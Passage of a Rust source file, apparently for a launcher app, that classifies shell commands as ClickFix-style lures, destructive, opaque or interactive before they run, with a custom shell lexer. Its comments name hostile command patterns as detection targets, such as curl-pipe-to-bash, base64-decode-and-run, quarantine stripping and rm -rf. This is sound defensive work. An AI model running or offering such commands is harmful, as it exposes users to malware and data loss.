//! What a command would do, read by local rules before it may run — pure, and never an LLM.
//!
//! ## The four answers
//!
//! - **Lure** (red): the shape of a ClickFix attack — a web page tells the user to "verify" by
//!   pasting a command, and the command downloads and runs something, decodes and runs something,
//!   strips Gatekeeper's quarantine, or puts up a fake password dialog. The 2025 wave on macOS
//!   (Atomic Stealer, Odyssey) used exactly `curl … | bash`, `echo … | base64 -d | bash`,
//!   `osascript` and `xattr -d com.apple.quarantine`. A launcher that runs a pasted line on ↵ is
//!   the ideal place to land one, so these are named in red and need a second ↵.
//! - **Destructive**: deletes, overwrites or rewrites something without asking — `rm -rf`,
//!   `git push -f`, `dd`, a `>` that truncates a file. A second ↵ too (`needs_confirmation`).
//! - **Interactive**: needs a terminal — a password prompt, an editor, a pager, a REPL. Dibs
//!   gives every child `/dev/null` for stdin and never handles a password, so these are handed to
//!   the user's terminal (`terminal.rs`) instead of run.
//! - **Normal**: everything else.
//!
//! A command can be several at once — `sudo rm -rf x` is destructive *and* interactive — so the
//! verdict carries every finding, and `risk` is the most serious.
//!
//! ## How it reads a command
//!
//! A small shell lexer ([`parse`]) splits the line into pipelines and simple commands, honouring
//! quotes, escapes, `$(…)`, backticks, `<(…)`, subshells and here-documents. Each simple command is
//! then unwrapped ([`invocations`]): leading `VAR=value`, and the wrappers that run another command
//! — `sudo`, `env`, `nohup`, `time`, `command`, `exec`, `nice`, `timeout`, `xargs`, `find -exec`,
//! and `sh -c '…'`/`eval '…'`, whose string is parsed again. Every rule runs on every invocation of
//! every pipeline segment. So `echo 'rm -rf /'` is an `echo` (normal) and `ls | xargs rm -rf` is
//! an `rm -rf` (destructive).
//!
//! **It errs towards flagging.** A false alarm costs a second ↵; a missed lure costs the user's
//! keychain. Where the lexer cannot follow something it treats the text as words, which is what a
//! cautious reader does too.
//!
//! ## What it is not
//!
//! Not a sandbox and not a guarantee: a script file run by name is opaque to it, and so is a
//! binary that deletes things. It catches what a person pasting a line would want caught, and it
//! is honest in the UI about being a reading of the text.

use serde::{Deserialize, Serialize};
use ts_rs::TS;

/// The most serious thing a command would do.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize, TS)]
#[serde(rename_all = "camelCase")]
#[ts(export, export_to = "../../packages/api/src/generated/")]
pub enum ShellRisk {
    Normal,
    Interactive,
    /// This check cannot read it all — a computed program name, inline code in another language,
    /// escapes — so it is not run on a single ↵.
    Opaque,
    Destructive,
    Lure,
}

/// Where the text of a command came from — which decides whether a single ↵ may run it.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, TS, Default)]
#[serde(rename_all = "camelCase")]
#[ts(export, export_to = "../../packages/api/src/generated/")]
pub enum ShellProvenance {
    /// Typed into the field.
    #[default]
    Typed,
    /// Pasted into the field (any part of it).
    Paste,
    /// Taken from a clip — "Pipe into command…" or a clip's text put in the field.
    Clip,
    /// Written by Ask.
    Ai,
    /// Dibs's own history: a re-run or an edit of one.
    History,
    /// The user's terminal history (Atuin, `$HISTFILE`), offered as a suggestion.
    Imported,
}

impl ShellProvenance {
    /// Text the user did not type in Dibs needs a second ↵ (safety rule 2). The user's own
    /// history, Dibs's or their terminal's, is theirs; a paste, a clip and an AI answer are not.
    pub fn is_foreign(self) -> bool {
        matches!(self, Self::Paste | Self::Clip | Self::Ai)
    }

    pub fn as_str(self) -> &'static str {
        match self {
            Self::Typed => "typed",
            Self::Paste => "paste",
            Self::Clip => "clip",
            Self::Ai => "ai",
            Self::History => "history",
            Self::Imported => "imported",
        }
    }

    pub fn parse(s: &str) -> Self {
        match s {
            "paste" => Self::Paste,
            "clip" => Self::Clip,
            "ai" => Self::Ai,
            "history" => Self::History,
            "imported" => Self::Imported,
            _ => Self::Typed,
        }
    }
}

/// What the classifier found, for the UI's badge and the second-↵ rule. Crosses IPC.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, TS)]
#[serde(rename_all = "camelCase")]
#[ts(export, export_to = "../../packages/api/src/generated/")]
pub struct ShellVerdict {
    pub risk: ShellRisk,
    /// One sentence per finding, worst first: "downloads a script and runs it (curl | sh)".
    pub reasons: Vec<String>,
    /// The program that needs a terminal, when one does: `vim`, `ssh`, `sudo`.
    pub interactive: Option<String>,
    /// More than one line — every line runs, and a paste can hide the second below the fold.
    pub multiline: bool,
    /// Control, bidi and zero-width characters in the text, which the field shows as visible marks.
    pub hidden_chars: u32,
    /// A single ↵ is not enough: the UI arms on the first and runs on the second, and `shell_run`
    /// refuses an unconfirmed run that needs one.
    pub needs_confirmation: bool,
}

/// One finding: the rule's risk and the sentence the user reads.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Finding {
    risk: ShellRisk,
    why: String,
}

/// Read `command` and say what it would do, for text that came from `provenance`.
pub fn classify(command: &str, provenance: ShellProvenance) -> ShellVerdict {
    classify_piped(command, provenance, false)
}

/// [`classify`], for a command that is handed text on stdin when `stdin_supplied`.
pub fn classify_piped(command: &str, provenance: ShellProvenance, stdin_supplied: bool) -> ShellVerdict {
    let text = command.trim_end_matches(['\n', '\r']);
    let hidden_chars = text.chars().filter(|c| is_hidden(*c)).count() as u32;
    let multiline = text.contains('\n') || text.contains('\r');

    let mut cx = Ctx { stdin_supplied, ..Ctx::default() };
    let script = parse(text);
    examine_script(&script, &mut cx, 0);
    let Ctx { mut findings, interactive, .. } = cx;

    let blanks = longest_blank_run(text);
    if blanks >= BLANK_RUN {
        findings.push(Finding {
            risk: ShellRisk::Opaque,
            why: format!("has {blanks} blanks in a row — anything after them may be out of sight"),
        });
    }

    if hidden_chars > 0 {
        // Red, with the lures: hiding characters is how a line is made to read differently from
        // what runs (Trojan Source), and nothing a person types needs one.
        findings.push(Finding {
            risk: ShellRisk::Lure,
            why: format!(
                "contains {hidden_chars} invisible character{} — shown as marks in the field",
                if hidden_chars == 1 { "" } else { "s" }
            ),
        });
    }

    findings.sort_by_key(|f| std::cmp::Reverse(f.risk));
    let mut reasons: Vec<String> = Vec::new();
    for finding in &findings {
        if !reasons.contains(&finding.why) {
            reasons.push(finding.why.clone());
        }
    }
    let risk = findings.first().map_or(ShellRisk::Normal, |f| f.risk);
    let needs_confirmation =
        multiline || hidden_chars > 0 || risk >= ShellRisk::Opaque || provenance.is_foreign();
    ShellVerdict {
        risk,
        reasons,
        interactive,
        multiline,
        hidden_chars,
        needs_confirmation,
    }
}

/// Characters that change what a line means without showing: C0/C1 controls (other than tab and
/// newline), bidi overrides and isolates (Trojan Source, CVE-2021-42574), zero-width characters
/// and the byte-order mark.
pub fn is_hidden(c: char) -> bool {
    matches!(c,
        '\u{0}'..='\u{8}' | '\u{b}'..='\u{1f}' | '\u{7f}'..='\u{9f}'
        | '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2060}'..='\u{2064}'
        | '\u{2066}'..='\u{2069}' | '\u{061c}' | '\u{feff}' | '\u{00ad}' | '\u{180e}')
}

// ─── The lexer ───────────────────────────────────────────────────────────────

/// A parsed command line: pipelines in the order they run.
#[derive(Debug, Default, Clone)]
struct Script {
    pipelines: Vec<Pipeline>,
    /// Functions defined in it, name and body — for the fork-bomb rule.
    functions: Vec<(String, Script)>,
}

#[derive(Debug, Default, Clone)]
struct Pipeline {
    segments: Vec<Segment>,
}

/// One simple command — or a subshell or group, whose script is nested.
#[derive(Debug, Default, Clone)]
struct Segment {
    words: Vec<String>,
    /// How each word was written — quoted, escaped, globbed, expanded — parallel to `words`.
    infos: Vec<WordInfo>,
    redirects: Vec<Redirect>,
    /// The text inside every `$(…)`, backtick pair and `<(…)`/`>(…)` in this command, each parsed.
    substitutions: Vec<Script>,
    /// `( … )` or `{ … }`.
    nested: Option<Box<Script>>,
    /// Here-document and here-string bodies, which become the command's stdin.
    heredocs: Vec<String>,
}

/// How a word was written, for the rules about what this check cannot read: a program name that
/// is quoted, escaped, a pattern, or the result of an expansion is not the text a person sees.
#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
struct WordInfo {
    /// Any quoting: `'…'`, `"…"` or `$'…'`.
    quoted: bool,
    /// A backslash escape outside quotes.
    escaped: bool,
    /// `$'…'` with an escape in it (`\x72\x6d` is `rm`).
    ansi_c: bool,
    /// An unquoted `*`, `?` or `[`: a pattern the shell replaces with what it matches.
    glob: bool,
    /// Begins with an expansion — `$VAR`, `${…}`, `$(…)`, a backtick — so its text is computed.
    expands: bool,
    /// Holds a command substitution anywhere.
    substituted: bool,
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct Redirect {
    /// `>`, `>>`, `>|`, `&>`, `&>>`, `<`, `>&`, `<&`, `<>`.
    op: String,
    target: String,
}

/// How deep `sh -c`, `eval` and substitutions may nest before the lexer stops following them.
/// Deep enough for anything a person types; bounded so a crafted line cannot recurse forever.
const MAX_DEPTH: usize = 6;

fn parse(text: &str) -> Script {
    parse_at(text, 0)
}

fn parse_at(text: &str, depth: usize) -> Script {
    let mut lexer = Lexer {
        chars: text.chars().collect(),
        at: 0,
        depth,
    };
    lexer.script(None)
}

struct Lexer {
    chars: Vec<char>,
    at: usize,
    depth: usize,
}

impl Lexer {
    fn peek(&self) -> Option<char> {
        self.chars.get(self.at).copied()
    }

    fn peek_at(&self, offset: usize) -> Option<char> {
        self.chars.get(self.at + offset).copied()
    }

    /// Parse until end of input, or until `close` (`)` or `}`) at this level.
    fn script(&mut self, close: Option<char>) -> Script {
        let mut script = Script::default();
        let mut pipeline = Pipeline::default();
        let mut segment = Segment::default();
        let mut pending_heredocs: Vec<String> = Vec::new();

        loop {
            self.skip_blanks();
            let Some(c) = self.peek() else { break };
            if Some(c) == close {
                self.at += 1;
                break;
            }
            match c {
                '#' => {
                    // A comment, at the start of a word.
                    while let Some(c) = self.peek() {
                        if c == '\n' {
                            break;
                        }
                        self.at += 1;
                    }
                }
                '\n' | ';' => {
                    self.at += 1;
                    if c == '\n' && !pending_heredocs.is_empty() {
                        for delimiter in std::mem::take(&mut pending_heredocs) {
                            let body = self.heredoc_body(&delimiter);
                            segment.heredocs.push(body);
                        }
                    }
                    finish_segment(&mut pipeline, &mut segment);
                    finish_pipeline(&mut script, &mut pipeline);
                }
                '&' | '|' => {
                    let next = self.peek_at(1);
                    if c == '&' && next == Some('>') {
                        // `&>` and `&>>`: stdout and stderr to a file.
                        self.at += 2;
                        let op = if self.peek() == Some('>') {
                            self.at += 1;
                            "&>>"
                        } else {
                            "&>"
                        };
                        self.skip_blanks();
                        let target = self.word_text();
                        segment.redirects.push(Redirect { op: op.into(), target });
                        continue;
                    }
                    self.at += 1;
                    if next == Some(c) {
                        // `&&` or `||`: a new pipeline.
                        self.at += 1;
                        finish_segment(&mut pipeline, &mut segment);
                        finish_pipeline(&mut script, &mut pipeline);
                    } else if c == '|' {
                        // `|` or `|&`.
                        if self.peek() == Some('&') {
                            self.at += 1;
                        }
                        finish_segment(&mut pipeline, &mut segment);
                    } else {
                        // `&`: backgrounded.
                        finish_segment(&mut pipeline, &mut segment);
                        finish_pipeline(&mut script, &mut pipeline);
                    }
                }
                '(' if segment.words.is_empty() && self.depth < MAX_DEPTH => {
                    self.at += 1;
                    let inner = self.nested(')');
                    segment.nested = Some(Box::new(inner));
                }
                '(' if segment.words.len() == 1 && self.peek_at(1) == Some(')') => {
                    // `name()` — a function definition. Its body is the next group.
                    self.at += 2;
                    let name = segment.words.pop().unwrap_or_default();
                    segment.infos.pop();
                    self.skip_blanks_and_newlines();
                    let body = match self.peek() {
                        Some('{') => {
                            self.at += 1;
                            self.nested('}')
                        }
                        Some('(') => {
                            self.at += 1;
                            self.nested(')')
                        }
                        _ => Script::default(),
                    };
                    script.functions.push((name, body));
                    segment = Segment::default();
                }
                ')' | '}' => {
                    // A stray closer — a `case` pattern's `a)` above all: what follows it is a
                    // command of its own, so it ends the one before rather than joining it, where
                    // `case $x in a) curl … | sh;; esac` hid the arm behind the `case` head.
                    self.at += 1;
                    finish_segment(&mut pipeline, &mut segment);
                    finish_pipeline(&mut script, &mut pipeline);
                }
                '(' => {
                    // A stray opener past the depth limit: skip it rather than loop on a character
                    // no other arm consumes.
                    self.at += 1;
                }
                '<' | '>' => {
                    self.redirect(&mut segment, None, &mut pending_heredocs);
                }
                _ => {
                    // A digit directly before `<`/`>` is a file descriptor: `2>&1`, `2>/dev/null`.
                    if c.is_ascii_digit() {
                        let mut j = self.at;
                        while self.chars.get(j).is_some_and(|c| c.is_ascii_digit()) {
                            j += 1;
                        }
                        if matches!(self.chars.get(j), Some('<' | '>')) {
                            let fd: String = self.chars[self.at..j].iter().collect();
                            self.at = j;
                            self.redirect(&mut segment, Some(fd), &mut pending_heredocs);
                            continue;
                        }
                    }
                    // `{` as a command word opens a group.
                    if c == '{'
                        && segment.words.is_empty()
                        && self.peek_at(1).is_some_and(char::is_whitespace)
                        && self.depth < MAX_DEPTH
                    {
                        self.at += 1;
                        let inner = self.nested('}');
                        segment.nested = Some(Box::new(inner));
                        continue;
                    }
                    if c == 'f' && segment.words.is_empty() && self.starts_with_word("function") {
                        // `function name { … }`
                        self.at += "function".len();
                        self.skip_blanks();
                        let name = self.word_text();
                        self.skip_blanks_and_newlines();
                        if self.peek() == Some('(') && self.peek_at(1) == Some(')') {
                            self.at += 2;
                            self.skip_blanks_and_newlines();
                        }
                        let body = if self.peek() == Some('{') {
                            self.at += 1;
                            self.nested('}')
                        } else {
                            Script::default()
                        };
                        script.functions.push((name, body));
                        continue;
                    }
                    let (word, subs, info) = self.word();
                    segment.substitutions.extend(subs);
                    segment.words.push(word);
                    segment.infos.push(info);
                }
            }
        }
        finish_segment(&mut pipeline, &mut segment);
        finish_pipeline(&mut script, &mut pipeline);
        script
    }

    fn starts_with_word(&self, word: &str) -> bool {
        let n = word.chars().count();
        self.chars[self.at..].iter().take(n).copied().eq(word.chars())
            && self.chars.get(self.at + n).is_none_or(|c| c.is_whitespace())
    }

    /// The script up to `close`, one level deeper — the same lexer, so nothing is copied.
    fn nested(&mut self, close: char) -> Script {
        self.depth += 1;
        let script = self.script(Some(close));
        self.depth -= 1;
        script
    }

    fn skip_blanks(&mut self) {
        while let Some(c) = self.peek() {
            if c == ' ' || c == '\t' {
                self.at += 1;
            } else if c == '\\' && self.peek_at(1) == Some('\n') {
                // A line continuation is a blank.
                self.at += 2;
            } else {
                break;
            }
        }
    }

    fn skip_blanks_and_newlines(&mut self) {
        while let Some(c) = self.peek() {
            if c.is_whitespace() {
                self.at += 1;
            } else {
                break;
            }
        }
    }

    fn redirect(&mut self, segment: &mut Segment, _fd: Option<String>, heredocs: &mut Vec<String>) {
        let c = self.peek().unwrap_or('>');
        self.at += 1;
        let mut op = c.to_string();
        if c == '<' {
            if self.peek() == Some('<') {
                self.at += 1;
                if self.peek() == Some('<') {
                    // `<<<` here-string: the next word is stdin.
                    self.at += 1;
                    self.skip_blanks();
                    let (body, subs, _) = self.word();
                    segment.substitutions.extend(subs);
                    segment.heredocs.push(body);
                    return;
                }
                // `<<` or `<<-` here-document: the body follows the end of this line.
                if self.peek() == Some('-') {
                    self.at += 1;
                }
                self.skip_blanks();
                let delimiter = self.word_text();
                heredocs.push(delimiter);
                return;
            }
            if self.peek() == Some('(') && self.depth < MAX_DEPTH {
                // `<(…)` process substitution, standing in a word's place.
                self.at += 1;
                let inner = self.nested(')');
                segment.substitutions.push(inner);
                segment.words.push("/dev/fd/63".into());
                segment.infos.push(WordInfo { substituted: true, ..WordInfo::default() });
                return;
            }
            if matches!(self.peek(), Some('&' | '>')) {
                op.push(self.peek().unwrap_or('&'));
                self.at += 1;
            }
        } else {
            if self.peek() == Some('(') && self.depth < MAX_DEPTH {
                // `>(…)`.
                self.at += 1;
                let inner = self.nested(')');
                segment.substitutions.push(inner);
                segment.words.push("/dev/fd/63".into());
                segment.infos.push(WordInfo { substituted: true, ..WordInfo::default() });
                return;
            }
            if matches!(self.peek(), Some('>' | '|' | '&')) {
                op.push(self.peek().unwrap_or('>'));
                self.at += 1;
            }
        }
        self.skip_blanks();
        let (target, subs, _) = self.word();
        segment.substitutions.extend(subs);
        segment.redirects.push(Redirect { op, target });
    }

    /// A here-document body: lines up to one that is exactly `delimiter` (leading tabs allowed).
    fn heredoc_body(&mut self, delimiter: &str) -> String {
        let mut body = String::new();
        loop {
            let start = self.at;
            while self.peek().is_some_and(|c| c != '\n') {
                self.at += 1;
            }
            let line: String = self.chars[start..self.at].iter().collect();
            let at_end = self.peek().is_none();
            if self.peek() == Some('\n') {
                self.at += 1;
            }
            if line.trim_start_matches('\t') == delimiter || at_end {
                if line.trim_start_matches('\t') != delimiter {
                    body.push_str(&line);
                }
                break;
            }
            body.push_str(&line);
            body.push('\n');
        }
        body
    }

    /// A word's text with quoting removed, for places that only need the text.
    fn word_text(&mut self) -> String {
        self.word().0
    }

    /// One word: quotes removed, escapes applied (`$'…'` decoded in full, so `$'\x72\x6d'` is
    /// read as `rm`), substitutions collected and left in place as `$(…)` so a rule reading the
    /// word can still see that one was there — and how it was written.
    fn word(&mut self) -> (String, Vec<Script>, WordInfo) {
        let mut out = String::new();
        let mut subs = Vec::new();
        let mut info = WordInfo::default();
        while let Some(c) = self.peek() {
            let at_start = out.is_empty();
            match c {
                ' ' | '\t' | '\n' | ';' | '&' | '|' | '<' | '>' | '(' | ')' => break,
                '\\' => {
                    self.at += 1;
                    match self.peek() {
                        Some('\n') => self.at += 1,
                        Some(next) => {
                            info.escaped = true;
                            out.push(next);
                            self.at += 1;
                        }
                        None => {}
                    }
                }
                '\'' => {
                    info.quoted = true;
                    self.at += 1;
                    while let Some(c) = self.peek() {
                        self.at += 1;
                        if c == '\'' {
                            break;
                        }
                        out.push(c);
                    }
                }
                '"' => {
                    info.quoted = true;
                    self.at += 1;
                    while let Some(c) = self.peek() {
                        let inner_start = out.is_empty();
                        match c {
                            '"' => {
                                self.at += 1;
                                break;
                            }
                            '\\' => {
                                self.at += 1;
                                if let Some(next) = self.peek() {
                                    if !matches!(next, '"' | '\\' | '$' | '`' | '\n') {
                                        out.push('\\');
                                    }
                                    if next != '\n' {
                                        out.push(next);
                                    }
                                    self.at += 1;
                                }
                            }
                            '$' if self.peek_at(1) == Some('(') => {
                                info.substituted = true;
                                info.expands |= inner_start;
                                subs.push(self.dollar_paren());
                                out.push_str("$(…)");
                            }
                            '`' => {
                                info.substituted = true;
                                info.expands |= inner_start;
                                subs.push(self.backtick());
                                out.push_str("$(…)");
                            }
                            '$' if self.peek_at(1).is_some_and(starts_expansion) => {
                                info.expands |= inner_start;
                                out.push(c);
                                self.at += 1;
                            }
                            _ => {
                                out.push(c);
                                self.at += 1;
                            }
                        }
                    }
                }
                '$' if self.peek_at(1) == Some('\'') => {
                    // ANSI-C quoting, `$'…'`: decoded in full before anything reads the word, so
                    // escapes cannot spell a program name the rules would not recognise.
                    info.quoted = true;
                    self.at += 2;
                    while let Some(c) = self.peek() {
                        self.at += 1;
                        match c {
                            '\'' => break,
                            '\\' => {
                                info.ansi_c = true;
                                if let Some(decoded) = self.ansi_c_escape() {
                                    out.push(decoded);
                                }
                            }
                            _ => out.push(c),
                        }
                    }
                }
                '$' if self.peek_at(1) == Some('(') => {
                    info.substituted = true;
                    info.expands |= at_start;
                    subs.push(self.dollar_paren());
                    out.push_str("$(…)");
                }
                '`' => {
                    info.substituted = true;
                    info.expands |= at_start;
                    subs.push(self.backtick());
                    out.push_str("$(…)");
                }
                '$' if self.peek_at(1).is_some_and(starts_expansion) => {
                    info.expands |= at_start;
                    out.push(c);
                    self.at += 1;
                }
                '*' | '?' | '[' => {
                    info.glob = true;
                    out.push(c);
                    self.at += 1;
                }
                _ => {
                    out.push(c);
                    self.at += 1;
                }
            }
        }
        (out, subs, info)
    }

    /// One escape inside `$'…'`, after its backslash: bash's set — `\n \t \r \a \b \e \f \v \\ \' \"
    /// \?`, `\xHH`, `\NNN` (octal), `\uHHHH`, `\UHHHHHHHH` and `\cX`.
    fn ansi_c_escape(&mut self) -> Option<char> {
        let c = self.peek()?;
        self.at += 1;
        let hex = |lexer: &mut Lexer, max: usize| -> Option<char> {
            let mut value = 0u32;
            let mut n = 0;
            while n < max {
                let Some(d) = lexer.peek().and_then(|c| c.to_digit(16)) else { break };
                value = value * 16 + d;
                lexer.at += 1;
                n += 1;
            }
            (n > 0).then(|| char::from_u32(value)).flatten()
        };
        Some(match c {
            'n' => '\n',
            't' => '\t',
            'r' => '\r',
            'a' => '\u{7}',
            'b' => '\u{8}',
            'e' | 'E' => '\u{1b}',
            'f' => '\u{c}',
            'v' => '\u{b}',
            'x' => return hex(self, 2),
            'u' => return hex(self, 4),
            'U' => return hex(self, 8),
            'c' => {
                let x = self.peek()?;
                self.at += 1;
                char::from_u32((x.to_ascii_uppercase() as u32) ^ 0x40)?
            }
            '0'..='7' => {
                let mut value = c.to_digit(8)?;
                for _ in 0..2 {
                    let Some(d) = self.peek().and_then(|c| c.to_digit(8)) else { break };
                    value = value * 8 + d;
                    self.at += 1;
                }
                char::from_u32(value)?
            }
            other => other,
        })
    }

    /// `$(…)` or `$((…))`, at `self.at` pointing at the `$`. Returns the inner script.
    fn dollar_paren(&mut self) -> Script {
        self.at += 2;
        if self.depth >= MAX_DEPTH {
            self.skip_balanced(')');
            return Script::default();
        }
        self.nested(')')
    }

    /// `` `…` ``, at the opening backtick.
    fn backtick(&mut self) -> Script {
        self.at += 1;
        let start = self.at;
        let mut end = self.chars.len();
        while let Some(c) = self.peek() {
            self.at += 1;
            if c == '\\' {
                self.at += 1;
            } else if c == '`' {
                end = self.at - 1;
                break;
            }
        }
        let end = end.clamp(start, self.chars.len());
        let inner: String = self.chars[start..end].iter().collect();
        if self.depth >= MAX_DEPTH {
            return Script::default();
        }
        parse_at(&inner, self.depth + 1)
    }

    fn skip_balanced(&mut self, close: char) {
        let mut level = 1;
        while let Some(c) = self.peek() {
            self.at += 1;
            if c == '(' {
                level += 1;
            } else if c == close {
                level -= 1;
                if level == 0 {
                    break;
                }
            }
        }
    }
}

/// What may follow `$` to make it an expansion rather than a dollar sign.
fn starts_expansion(c: char) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, '_' | '{' | '@' | '*' | '#' | '?' | '$' | '!' | '-')
}

fn finish_segment(pipeline: &mut Pipeline, segment: &mut Segment) {
    let done = std::mem::take(segment);
    if !done.words.is_empty()
        || done.nested.is_some()
        || !done.redirects.is_empty()
        || !done.substitutions.is_empty()
    {
        pipeline.segments.push(done);
    }
}

fn finish_pipeline(script: &mut Script, pipeline: &mut Pipeline) {
    let done = std::mem::take(pipeline);
    if !done.segments.is_empty() {
        script.pipelines.push(done);
    }
}

// ─── Unwrapping ──────────────────────────────────────────────────────────────

/// A program and its arguments, after the wrappers around it are taken off.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Invocation {
    /// The basename, as typed: `rm`, not `/bin/rm`.
    program: String,
    /// The program as typed, path included — for the "runs a program from /tmp" rule.
    path: String,
    args: Vec<String>,
    /// The wrappers it was found inside, outermost first: `sudo`, `xargs`, `sh -c`.
    via: Vec<String>,
}

/// Every program a segment's words would run, wrappers unwrapped. A `sh -c '…'` or `eval` comes
/// back as the scripts to examine instead, in `scripts`.
fn invocations(words: &[String], via: &[String], scripts: &mut Vec<String>, out: &mut Vec<Invocation>, depth: usize) {
    if depth > MAX_DEPTH {
        return;
    }
    // Leading assignments are environment, not a program; a reserved word that introduces a command
    // (`then`, `do`, `!`, `{`…) is followed by the command — read as the program, `do` would hide
    // `do curl … | sh` from every rule. A loop's header and a case's subject are no command at all.
    let mut i = 0;
    loop {
        while i < words.len() && is_assignment(&words[i]) {
            i += 1;
        }
        match words.get(i).map(String::as_str) {
            Some("do" | "then" | "else" | "elif" | "if" | "while" | "until" | "!" | "{") => i += 1,
            Some("for" | "select" | "case" | "in" | "esac" | "done" | "fi" | "}" | ";;") => return,
            _ => break,
        }
    }
    let Some(first) = words.get(i) else { return };
    let path = first.clone();
    let program = basename(first).to_owned();
    let args: Vec<String> = words[i + 1..].to_vec();
    /// The command a wrapper runs, examined as if typed alone, remembering what wrapped it.
    fn wrap(name: &str, rest: &[String], via: &[String], scripts: &mut Vec<String>, out: &mut Vec<Invocation>, depth: usize) {
        let mut via = via.to_vec();
        via.push(name.to_owned());
        invocations(rest, &via, scripts, out, depth + 1);
    }

    match program.as_str() {
        "sudo" | "doas" => {
            out.push(Invocation { program: program.clone(), path, args: args.clone(), via: via.to_vec() });
            let rest = skip_options(&args, &["-u", "-g", "-h", "-p", "-C", "-D", "-r", "-t", "-U", "-T"]);
            wrap(&program, rest, via, scripts, out, depth);
        }
        "env" => {
            let mut rest = skip_options(&args, &["-u", "-S", "-C", "-P"]);
            while rest.first().is_some_and(|w| is_assignment(w)) {
                rest = &rest[1..];
            }
            if rest.is_empty() {
                out.push(Invocation { program, path, args, via: via.to_vec() });
            } else {
                wrap("env", rest, via, scripts, out, depth);
            }
        }
        "nohup" | "time" | "command" | "builtin" | "exec" | "noglob" | "unbuffer" | "chronic" | "caffeinate"
        | "nice" | "stdbuf" | "ionice" | "arch" | "gtime" => {
            let rest = skip_options(&args, &["-n", "-t", "-w", "-c", "-i", "-o", "-e"]);
            if rest.is_empty() {
                out.push(Invocation { program, path, args, via: via.to_vec() });
            } else {
                wrap(&program, rest, via, scripts, out, depth);
            }
        }
        "timeout" | "gtimeout" => {
            let rest = skip_options(&args, &["-s", "-k", "--signal", "--kill-after"]);
            // Then the duration.
            let rest = if rest.is_empty() { rest } else { &rest[1..] };
            wrap(&program, rest, via, scripts, out, depth);
        }
        "watch" => {
            out.push(Invocation { program: program.clone(), path, args: args.clone(), via: via.to_vec() });
            let rest = skip_options(&args, &["-n", "-d", "--interval"]);
            wrap("watch", rest, via, scripts, out, depth);
        }
        "xargs" => {
            let rest = skip_options(&args, &["-n", "-I", "-i", "-P", "-L", "-l", "-d", "-E", "-e", "-s", "-J", "-R", "-a"]);
            if rest.is_empty() {
                // `xargs` alone runs `echo`.
                out.push(Invocation { program, path, args, via: via.to_vec() });
            } else {
                wrap("xargs", rest, via, scripts, out, depth);
            }
        }
        "eval" => {
            out.push(Invocation { program: program.clone(), path, args: args.clone(), via: via.to_vec() });
            scripts.push(args.join(" "));
        }
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "fish" | "tcsh" | "csh" | "ash" => {
            out.push(Invocation { program: program.clone(), path, args: args.clone(), via: via.to_vec() });
            if let Some(at) = args.iter().position(|a| a == "-c" || (a.starts_with('-') && !a.starts_with("--") && a.contains('c') && a.len() <= 4)) {
                if let Some(script) = args.get(at + 1) {
                    scripts.push(script.clone());
                }
            }
        }
        "find" => {
            out.push(Invocation { program: program.clone(), path, args: args.clone(), via: via.to_vec() });
            let mut k = 0;
            while k < args.len() {
                if matches!(args[k].as_str(), "-exec" | "-execdir" | "-ok" | "-okdir") {
                    let start = k + 1;
                    let mut end = start;
                    while end < args.len() && args[end] != ";" && args[end] != "+" {
                        end += 1;
                    }
                    wrap("find -exec", &args[start..end], via, scripts, out, depth);
                    k = end;
                }
                k += 1;
            }
        }
        _ => out.push(Invocation { program, path, args, via: via.to_vec() }),
    }
}

/// `args` after the options a wrapper takes, so the rest is the wrapped command. `valued` are the
/// options that take a separate value (`sudo -u root`).
fn skip_options<'a>(args: &'a [String], valued: &[&str]) -> &'a [String] {
    let mut i = 0;
    while i < args.len() {
        let a = args[i].as_str();
        if a == "--" {
            return &args[i + 1..];
        }
        if !a.starts_with('-') || a == "-" {
            break;
        }
        if valued.contains(&a) {
            i += 2;
        } else {
            i += 1;
        }
    }
    &args[i.min(args.len())..]
}

fn is_assignment(word: &str) -> bool {
    let Some((name, _)) = word.split_once('=') else {
        return false;
    };
    !name.is_empty()
        && name.chars().next().is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
        && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
}

fn basename(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or(path)
}

// ─── The rules ───────────────────────────────────────────────────────────────

/// What examining a script has found so far — and the files it downloaded, for the
/// download-then-run rule, which spans `&&` and `;`.
#[derive(Debug, Default)]
struct Ctx {
    findings: Vec<Finding>,
    interactive: Option<String>,
    downloads: Vec<String>,
    /// The clipboard's text is run as code (`pbpaste | sh`, `sh -c "$(pbpaste)"`).
    clipboard: bool,
    /// Text is piped in (`!|`, a follow-up): a shell or interpreter reading its script from stdin
    /// runs that text rather than waiting at a prompt, so it needs no terminal.
    stdin_supplied: bool,
}

impl Ctx {
    fn flag(&mut self, risk: ShellRisk, why: impl Into<String>) {
        self.findings.push(Finding { risk, why: why.into() });
    }
}

fn examine_script(script: &Script, cx: &mut Ctx, depth: usize) {
    if depth > MAX_DEPTH {
        return;
    }
    fork_bombs(script, &mut cx.findings);
    for (_, body) in &script.functions {
        examine_script(body, cx, depth + 1);
    }
    for pipeline in &script.pipelines {
        examine_pipeline(pipeline, cx, depth);
    }
}

/// The interpreters that take a program inline, and the flag that gives it. That code is another
/// language this check cannot read, so it is never a single-↵ run.
const INLINE_CODE: &[(&str, &[&str])] = &[
    ("python", &["-c"]),
    ("python2", &["-c"]),
    ("python3", &["-c"]),
    ("perl", &["-e", "-E"]),
    ("ruby", &["-e"]),
    ("node", &["-e", "-p", "--eval", "--print"]),
    ("bun", &["-e", "--eval", "-p", "--print"]),
    ("deno", &["eval"]),
    ("php", &["-r"]),
    ("lua", &["-e"]),
    ("Rscript", &["-e"]),
    ("julia", &["-e"]),
    ("swift", &["-e"]),
    ("pwsh", &["-c", "-command", "-Command"]),
    ("tclsh", &["-c"]),
];

fn inline_code(inv: &Invocation) -> bool {
    let program = if inv.program.starts_with("python3.") { "python3" } else { inv.program.as_str() };
    INLINE_CODE
        .iter()
        .find(|(p, _)| *p == program)
